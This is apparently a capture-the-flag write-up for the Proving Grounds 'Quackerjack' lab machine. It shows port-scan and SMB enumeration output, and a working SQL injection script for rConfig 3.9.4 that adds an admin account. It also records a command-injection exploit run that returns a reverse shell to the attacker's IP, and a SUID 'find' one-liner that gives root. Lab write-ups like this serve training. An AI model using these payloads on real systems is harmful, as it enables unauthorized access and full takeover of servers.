## Initial Foothold

Port scan `192.168.189.57`
```
PORT     STATE SERVICE      VERSION
21/tcp   open  ftp          vsftpd 3.0.2
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: TIMEOUT
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.45.195
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 1
|      vsFTPd 3.0.2 - secure, fast, stable
|_End of status
22/tcp   open  ssh          OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 a2:ec:75:8d:86:9b:a3:0b:d3:b6:2f:64:04:f9:fd:25 (RSA)
|   256 b6:d2:fd:bb:08:9a:35:02:7b:33:e3:72:5d:dc:64:82 (ECDSA)
|_  256 08:95:d6:60:52:17:3d:03:e4:7d:90:fd:b2:ed:44:86 (ED25519)
80/tcp   open  http         Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/5.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/5.4.16
| http-methods: 
|   Supported Methods: GET HEAD POST OPTIONS TRACE
|_  Potentially risky methods: TRACE
|_http-title: Apache HTTP Server Test Page powered by CentOS
111/tcp  open  rpcbind      2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|_  100000  3,4          111/udp6  rpcbind
139/tcp  open  netbios-ssn?
445/tcp  open  netbios-ssn  Samba smbd 4.10.4 (workgroup: SAMBA)
3306/tcp open  mysql        MariaDB 10.3.23 or earlier (unauthorized)
8081/tcp open  http         Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/5.4.16)
```
Ports
- 21 (ftp) - login anonymously but is in extended passive mode
- 139, 445 (smb) - shares are default shares. Enum4linux could not get any users.
```
Share Enumeration on 192.168.189.57           
Sharename       Type      Comment
---------       ----      -------
print$          Disk      Printer Drivers
IPC$            IPC       IPC Service (Samba 4.10.4)
Reconnecting with SMB1 for workgroup listing.
...
...
[+] Enumerating users using SID S-1-5-21-358648085-943178687-145195208 and logon username '', password ''                                                   

S-1-5-21-358648085-943178687-145195208-501 QUACKERJACK\nobody (Local User)                                                                                  
S-1-5-21-358648085-943178687-145195208-513 QUACKERJACK\None (Domain Group)

[+] Enumerating users using SID S-1-5-32 and logon username '', password ''                                                                                 
S-1-5-32-544 BUILTIN\Administrators (Local Group)                                                                                                           
S-1-5-32-545 BUILTIN\Users (Local Group)
S-1-5-32-546 BUILTIN\Guests (Local Group)
S-1-5-32-547 BUILTIN\Power Users (Local Group)
S-1-5-32-548 BUILTIN\Account Operators (Local Group)
S-1-5-32-549 BUILTIN\Server Operators (Local Group)
S-1-5-32-550 BUILTIN\Print Operators (Local Group)

```
- 3306 (mysql) failed to login with root
```
┌──(kali㉿kali)-[~/offsec/quackerjack]
└─$ mysql -u root -p -h 192.168.189.57 --skip-ssl
Enter password: 
ERROR 1130 (HY000): Host '192.168.45.195' is not allowed to connect to this MariaDB server
```
- 80(web) - Centos default page. Feroxbuster can't find anything.
- 8081(web) - needed to use https to access webpage. `admin:admin` and `root:root` don't work in login page on rconfig login site.

rConfig version is 3.9.4. We found an exploit on exploitdb.
rConfig 3.9.4 - 'searchField' Unauthenticated SQL Injection (SQLi) / 'path' Command Injection / Local Privilege Escalation (LPE) / Remote Code Execution 
https://www.exploit-db.com/exploits/48261

Edit line 78 to make sure the request don't verify for SSL. Fire the exploit but did not catch a reverse shell.
```
# Line 78
request = requests.session()
request.verify = False


┌──(kali㉿kali)-[~/offsec/quackerjack]
└─$ python3 48261.py https://192.168.189.57:8081 192.168.45.195 445
rConfig - 3.9 - Unauthenticated root RCE
[+] Adding a temporary admin user...
[+] Authenticating as eodmsfkxyc...
[+] Logged in successfully, triggering the payload...
[+] Check your listener !
[-] The command was not executed by the target or you forgot to open a listener...
[+] Removing the temporary admin user...
[+] Done.

```

Decide to only keep the first portion of the code to try to create and admin account. Login with `fake_user:admin`
```
import requests
import sys
import urllib.parse
import string
import random
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
from requests.exceptions import Timeout

print ("rConfig - 3.9 - Unauthenticated root RCE")

if len(sys.argv) != 4:
    print ("[+] Usage : ./rconfig_exploit.py https://target yourIP yourPort")
    exit()

target = sys.argv[1]
ip = sys.argv[2]
port = sys.argv[3]

vuln_page="/commands.inc.php"
vuln_parameters="?searchOption=contains&searchField=vuln&search=search&searchColumn=command"
def generateUsername(stringLength=8):
    u= string.ascii_lowercase
    return ''.join(random.sample(u,stringLength))

print ("[+] Adding a temporary admin user...")
fake_id = str(random.randint(200,900))
fake_user = 'fake_user'
fake_pass_md5 = "21232f297a57a5a743894a0e4a801fc3" # hash of 'admin'
fake_userid_md5 = "6c97424dc92f14ae78f8cc13cd08308d"
userleveladmin = 9 # Administrator
addUserPayload="%20;INSERT%20INTO%20`users`%20(`id`,%20`username`,%20`password`,%20`userid`,%20`userlevel`,%20`email`,%20`timestamp`,%20`status`)%20VALUES%20("+fake_id+",%20'"+fake_user+"',%20'"+fake_pass_md5+"',%20'"+fake_userid_md5+"',%209,%20'"+fake_user+"@domain.com',%201346920339,%201);--"
encoded_request = target+vuln_page+vuln_parameters+addUserPayload
firstrequest = requests.session()
exploit_req = firstrequest.get(encoded_request,verify=False)
```

We found another exploit on exploitdb. rConfig 3.9.4 - 'search.crud.php' Remote Command Injection. Fire the exploit and obtain a revshell
```
┌──(kali㉿kali)-[~/offsec/quackerjack]
└─$ searchsploit -m 48241    
  Exploit: rConfig 3.9.4 - 'search.crud.php' Remote Command Injection
      URL: https://www.exploit-db.com/exploits/48241
     Path: /usr/share/exploitdb/exploits/php/webapps/48241.py
    Codes: CVE-2020-10879
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/kali/offsec/quackerjack/48241.py

┌──(kali㉿kali)-[~/offsec/quackerjack]
└─$ python3 48241.py https://192.168.189.57:8081 fake_user admin 192.168.45.195 445     
```

### Alternative
https://medium.com/@Dpsypher/proving-grounds-practice-quackerjack-373b0e4255e5
rConfig 3.9 - 'searchColumn' SQL Injection
We will derive an admin hash, and crack it obtaining credentials `admin:abgrtyu`.


## Privesc
- `sudo -l` - na
- Check SUID - find
- Check capabilities - na
- id - na

Quick solve
```
bash-4.2$ find . -exec /bin/sh -p \; -quit
sh-4.2# whoami
root
```